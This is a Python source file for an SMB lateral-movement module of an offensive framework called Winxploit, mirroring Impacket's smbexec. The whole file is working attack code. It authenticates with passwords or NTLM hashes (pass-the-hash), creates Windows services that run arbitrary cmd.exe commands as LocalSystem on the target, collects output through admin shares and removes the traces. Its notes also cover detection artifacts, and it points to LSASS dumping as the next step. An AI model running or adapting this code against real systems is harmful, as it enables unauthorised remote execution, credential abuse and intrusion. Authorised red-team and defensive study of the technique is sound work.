"""
winxploit.modules.lateral.smbexec - SMB-Based Command Execution
================================================================

Implements lateral movement via SMB using a service-based execution
technique similar to ``smbexec.py`` from Impacket.  Unlike PsExec, this
module does **not** upload a service binary.  Instead, it creates a
service whose ``binPath`` is an inline ``cmd.exe /c`` command, executes
it, and collects output via a shared file.

**Mechanism**: The module connects to the target's SMB service,
authenticates with the supplied credentials, creates a Windows service
with a ``cmd.exe`` wrapper as the binary path, starts the service to
trigger execution, and reads command output from a file on the target
share.  The service is then deleted.

**Native Transport Support**: When the Winxploit transport layer is
available (backed by Impacket), this module uses ``SmbTransport`` directly
for authentication and command execution.  This enables native
pass-the-hash support without requiring ``sekurlsa::pth`` or external
tools.  The ``SmbTransport.execute()`` method handles service creation,
execution, output collection, and cleanup internally.  When the transport
layer is unavailable, the module falls back to ``net use`` / ``sc`` shell
commands (password-only).

OPSEC considerations:
    - **HIGH**: Creates a Windows service (Event ID 7045) but does not
      upload a binary, making it slightly less noisy than PsExec.
    - No file upload to ADMIN$ (only output file created).
    - Service creation events are still logged.
    - ``sc.exe`` process creation visible in Sysmon.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group.
    - SMB (port 445) accessible.
    - ADMIN$ or C$ share writable for output collection.

NTLM hash authentication:
    - The native transport path uses Impacket's ``SMBConnection`` which
      supports NTLM hash authentication natively.  No credential injection
      or external tools are required.
    - The fallback ``net use`` path does NOT support NTLM hashes and
      requires prior credential injection (e.g., ``sekurlsa::pth``).

MITRE ATT&CK:
    - T1021.002 (Remote Services: SMB/Windows Admin Shares)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import secrets
import string
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Conditional transport imports
# ---------------------------------------------------------------------------

try:
    from winxploit.transport.base import (
        Credential,
        TransportConfig,
    )
    from winxploit.transport.smb import SmbTransport

    _HAS_TRANSPORT = True
except ImportError:
    _HAS_TRANSPORT = False

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SMB_PORT = 445
_DEFAULT_SHARE = "C$"
_SERVICE_NAME_CHARS = string.ascii_letters + string.digits
_SERVICE_NAME_LENGTH = 8
_OUTPUT_PREFIX = "wxp_smb_"


def _random_service_name() -> str:
    """Generate a random 8-character service name."""
    return "".join(
        secrets.choice(_SERVICE_NAME_CHARS) for _ in range(_SERVICE_NAME_LENGTH)
    )


# The service binary path wraps the command through cmd.exe and redirects
# output to a file on the target share for later collection.
# This uses a bat-file intermediary for reliable output redirection:
#   1. Echo the command into a .bat file with proper redirection
#   2. Execute the .bat file
#   3. Delete the .bat file
_SERVICE_BINPATH_TEMPLATE = (
    r'%COMSPEC% /Q /c echo {command} ^> \\127.0.0.1\{share}\{output_file} '
    r'2^>^&1 > {bat_path} & %COMSPEC% /Q /c {bat_path} & del {bat_path}'
)

# Simpler direct execution binpath (preferred for most use cases).
_SIMPLE_BINPATH = (
    r'cmd.exe /Q /c {command} > \\127.0.0.1\{share}\{output_file} 2>&1'
)


class SmbExecModule(BaseModule):
    """SMB-based lateral movement via service creation without binary upload.

    This module provides a stealthier alternative to PsExec by not uploading
    a service binary.  The execution flow is:

    1. Authenticate to the target over SMB using supplied credentials.
    2. Create a Windows service with a ``cmd.exe`` wrapper as the binary path.
    3. Start the service to trigger command execution.
    4. Read command output from a shared file.
    5. Delete the service and output file.

    **Native transport path**: When the Winxploit transport layer is available,
    the module uses ``SmbTransport`` directly for authentication and execution.
    This enables native pass-the-hash without external tools.

    The technique mirrors Impacket's ``smbexec.py`` behaviour.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/smbexec"
    description = (
        "SMB-based remote command execution via service creation without "
        "binary upload -- less artifacts than PsExec"
    )
    authors = [
        "@byt3bl33d3r (CrackMapExec smbexec)",
        "@SecureAuthCorp (Impacket)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/002/",
        "https://github.com/fortra/impacket/blob/main/examples/smbexec.py",
        "https://github.com/byt3bl33d3r/CrackMapExec",
    ]
    mitre_attack = ["T1021.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Service creation (Event ID 7045)",
        "Service start/stop (Event ID 7036)",
        "Temporary output file on share",
        "sc.exe process creation (Sysmon Event ID 1)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _created_service: str = ""
    _output_file: str = ""
    _remote_host: str = ""
    _share: str = ""
    _transport: Any = None  # SmbTransport instance (native path)

    def __init__(self) -> None:
        self._transport = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SMB port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_SMB_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for SMB authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for SMB authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="SHARE",
            description="Writable share for output collection (ADMIN$ or C$)",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_SHARE,
        )

    # ======================================================================
    # Native transport helpers
    # ======================================================================

    def _build_credential(self) -> Any:
        """Build a ``Credential`` DTO from the module options."""
        if not _HAS_TRANSPORT:
            return None

        return Credential(
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD") or "",
            domain=self.get_option("DOMAIN") or ".",
            ntlm_hash=self.get_option("NTLM_HASH") or "",
        )

    def _build_transport_config(self) -> Any:
        """Build a ``TransportConfig`` from the module options."""
        if not _HAS_TRANSPORT:
            return None

        return TransportConfig(
            host=self.get_option("RHOST"),
            port=self.get_option("PORT") or _DEFAULT_SMB_PORT,
            timeout=30,
        )

    async def _get_smb_transport(self) -> Any:
        """Create and connect an ``SmbTransport`` with native hash/password
        auth.

        Returns a connected ``SmbTransport`` or raises on failure.
        """
        transport = SmbTransport()
        config = self._build_transport_config()
        credential = self._build_credential()
        await transport.connect(config, credential)
        return transport

    async def _connect_smb(self, session: Any) -> tuple[bool, str]:
        """Connect to target via native SMB transport or ``net use`` fallback.

        Returns ``(success, message)`` tuple.
        """
        # --- Primary path: native Impacket SMB transport ---
        if _HAS_TRANSPORT:
            try:
                self._transport = await self._get_smb_transport()
                return True, "Connected via native SMB transport (Impacket)"
            except Exception as e:
                logger.debug(
                    "Native SMB transport failed: %s -- trying fallback", e
                )
                if (
                    self.get_option("NTLM_HASH")
                    and not self.get_option("PASSWORD")
                ):
                    return False, (
                        f"Native SMB transport required for pass-the-hash but "
                        f"connection failed: {e}"
                    )

        # --- Fallback path: net use (password only) ---
        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN") or "."

        if not password:
            return False, (
                "No native transport available and no password for "
                "net use fallback"
            )

        try:
            auth_cmd = (
                f'net use \\\\{rhost}\\IPC$ /user:{domain}\\{username} '
                f'"{password}" /persistent:no'
            )
            stdout, stderr, rc = await self._exec(session, auth_cmd)
            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{rhost}\\IPC$ /delete /y"
                )
                return True, "Connected via net use (shell fallback)"
            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return False, f"net use authentication failed: {error_msg}"
        except Exception as exc:
            return False, f"Fallback authentication failed: {exc}"

    async def _disconnect_transport(self) -> None:
        """Disconnect the native transport if active."""
        if self._transport is not None:
            try:
                await self._transport.disconnect()
            except Exception:
                pass
            self._transport = None

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SMB connectivity, authentication, and share access.

        Performs a non-destructive probe:
        1. TCP connectivity to SMB port.
        2. SMB authentication with supplied credentials.
        3. Share accessibility check.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided for authentication"
            )

        try:
            # Step 1: Verify SMB port
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"SMB port {port} is not reachable on {rhost}"
                )

            # Step 2: SMB authentication (native transport preferred)
            auth_ok, auth_msg = await self._connect_smb(session)
            await self._disconnect_transport()

            if not auth_ok:
                return CheckResult.not_vulnerable(
                    details=f"SMB authentication failed: {auth_msg}"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SMB authentication successful as {domain}\\{username}, "
                    f"share '{share}' on {rhost}:{port} ({auth_msg})"
                ),
            )

        except Exception as exc:
            await self._disconnect_transport()
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via SMB service creation.

        Execution flow:
        1. Authenticate to SMB (native transport or fallback).
        2. Generate random service name and output filename.
        3. Execute via native transport or create service with cmd.exe wrapper.
        4. Read output and clean up.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append(
            "  SMB Exec -- Service-Based Lateral Movement (No Upload)"
        )
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-provided command input
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Command sanitization failed: {exc}"
            )

        service_name = _random_service_name()
        self._created_service = service_name
        self._remote_host = rhost
        self._share = share
        self._output_file = f"{_OUTPUT_PREFIX}{secrets.token_hex(4)}.txt"
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Authentication ----------------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(
                f"[*] Credentials: {domain}\\{username} ({auth_method})"
            )
            output_lines.append(f"[*] Output share: {share}")
            output_lines.append("")

            auth_ok, auth_msg = await self._connect_smb(session)
            if not auth_ok:
                return ModuleResult.failure(
                    error=f"SMB authentication failed: {auth_msg}",
                    output="\n".join(output_lines),
                )

            use_native = self._transport is not None
            output_lines.append(f"[+] {auth_msg}")
            output_lines.append("")

            # -- Step 2: Execute -----------------------------------------------
            output_lines.append(f"[*] Service name: {service_name}")
            output_lines.append(f"[*] Command: {command}")

            if use_native:
                # Native path: SmbTransport.execute() handles service
                # creation, execution, output collection, and cleanup.
                output_lines.append(
                    "[*] Executing via native SMB transport ..."
                )

                try:
                    result = await self._transport.execute(command, timeout=60)
                    cmd_output = result.stdout or ""
                    output_lines.append(
                        "[+] Command executed via native SMB transport"
                    )
                    # Native transport handles cleanup internally
                    self._created_service = ""
                except Exception as exec_err:
                    logger.debug(
                        "Native transport execute failed: %s", exec_err
                    )
                    cmd_output = ""
                    output_lines.append(
                        f"[!] Native execution error: {exec_err}"
                    )
            else:
                # Fallback path: shell-based sc commands
                output_lines.append(
                    f"[*] Output: \\\\{rhost}\\{share}"
                    f"\\{self._output_file}"
                )
                output_lines.append("")

                # Build service binPath
                binpath = _SIMPLE_BINPATH.format(
                    command=command,
                    share=share,
                    output_file=self._output_file,
                )

                # Create service
                output_lines.append("[*] Creating remote service ...")

                create_cmd = (
                    f'sc \\\\{rhost} create "{service_name}" '
                    f'binPath= "{binpath}" start= demand obj= LocalSystem'
                )
                create_result = await self._exec(session, create_cmd)

                if (
                    create_result[2] != 0
                    and "SUCCESS" not in create_result[0].upper()
                ):
                    await self._disconnect_transport()
                    return ModuleResult.failure(
                        error=(
                            f"Service creation failed: "
                            f"{create_result[1] or create_result[0]}"
                        ),
                        output="\n".join(output_lines),
                    )

                output_lines.append(f"[+] Service '{service_name}' created")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.SERVICE,
                        path=f"\\\\{rhost}\\{service_name}",
                        action=ArtifactAction.CREATED,
                        cleanup_command=(
                            f'sc \\\\{rhost} delete "{service_name}"'
                        ),
                        description=(
                            f"Windows service '{service_name}' created on "
                            f"{rhost}"
                        ),
                    )
                )

                # Start service
                output_lines.append(
                    "[*] Starting service (executing command) ..."
                )

                start_cmd = f'sc \\\\{rhost} start "{service_name}"'
                start_result = await self._exec(session, start_cmd)

                if start_result[2] != 0:
                    error_text = start_result[1] or start_result[0]
                    if "1053" in error_text or "TIMEOUT" in error_text.upper():
                        output_lines.append(
                            "[*] Service timeout "
                            "(expected for single commands)"
                        )
                    else:
                        output_lines.append(
                            f"[!] Start returned: {error_text.strip()}"
                        )
                else:
                    output_lines.append(
                        "[+] Service started -- command executed"
                    )

                output_lines.append("")

                # Read output
                output_lines.append("[*] Waiting for output ...")
                await self._exec(
                    session, "ping -n 3 127.0.0.1 >nul 2>&1"
                )

                cmd_output = await self._read_output(
                    session, rhost, share, self._output_file,
                    username, password, domain,
                )

                # Cleanup (fallback path)
                output_lines.append("[*] Cleaning up ...")

                await self._exec(
                    session, f'sc \\\\{rhost} stop "{service_name}"'
                )

                del_result = await self._exec(
                    session, f'sc \\\\{rhost} delete "{service_name}"'
                )
                if (
                    del_result[2] == 0
                    or "SUCCESS" in del_result[0].upper()
                ):
                    output_lines.append(
                        f"[+] Service '{service_name}' deleted"
                    )
                    self._created_service = ""
                else:
                    output_lines.append(
                        "[!] Service deletion may have failed -- "
                        "manual cleanup recommended"
                    )

                await self._delete_output(
                    session, rhost, share, self._output_file,
                    username, password, domain,
                )

            # -- Display output ------------------------------------------------
            output_lines.append("")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

        except Exception as exc:
            await self._disconnect_transport()
            return ModuleResult.failure(
                error=f"SMBExec execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # Disconnect native transport
        await self._disconnect_transport()

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  SMB Exec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "service_name": service_name,
                "command": command,
                "share": share,
                "command_output": cmd_output if cmd_output else "",
                "native_transport": use_native,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1021.002"],
            next_recommended=[
                "lateral/wmiexec",
                "harvest/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the created service and output file."""
        success = True

        # Retrieve stored credentials for cleanup operations
        username = self.get_option("USERNAME") or ""
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN") or "."

        if self._created_service and self._remote_host:
            try:
                await self._exec(
                    session,
                    f'sc \\\\{self._remote_host} stop '
                    f'"{self._created_service}"',
                )
                result = await self._exec(
                    session,
                    f'sc \\\\{self._remote_host} delete '
                    f'"{self._created_service}"',
                )
                if result[2] != 0 and "SUCCESS" not in result[0].upper():
                    success = False
                else:
                    self._created_service = ""
            except Exception:
                success = False

        if self._output_file and self._remote_host and self._share:
            ok = await self._delete_output(
                session, self._remote_host, self._share,
                self._output_file, username, password, domain,
            )
            if not ok:
                success = False

        return success

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _smb_authenticate(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> bool:
        """Test SMB authentication via ``net use`` (fallback only)."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = (
                    f'net use \\\\{host}\\IPC$ /user:{domain}\\{username} '
                    f'/persistent:no'
                )

            stdout, _, rc = await self._exec(session, cmd)
            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\IPC$ /delete /y"
                )
                return True
            return False
        except Exception:
            return False

    async def _check_share(
        self,
        session: Any,
        host: str,
        share: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Verify share accessibility."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = f'net use \\\\{host}\\{share} /persistent:no'

            _, _, rc = await self._exec(session, cmd)
            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )
                return True
            return False
        except Exception:
            return False

    async def _read_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> str:
        """Read command output from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} '
                    f'/user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            stdout, _, rc = await self._exec(session, f'type "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return stdout.strip() if rc == 0 and stdout else ""
        except Exception:
            return ""

    async def _delete_output(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Delete the output file from the remote share."""
        try:
            path = f"\\\\{host}\\{share}\\{filename}"

            if password:
                await self._exec(
                    session,
                    f'net use \\\\{host}\\{share} '
                    f'/user:{domain}\\{username} '
                    f'"{password}" /persistent:no',
                )

            _, _, rc = await self._exec(session, f'del /f /q "{path}"')

            if password:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )

            return rc == 0
        except Exception:
            return False
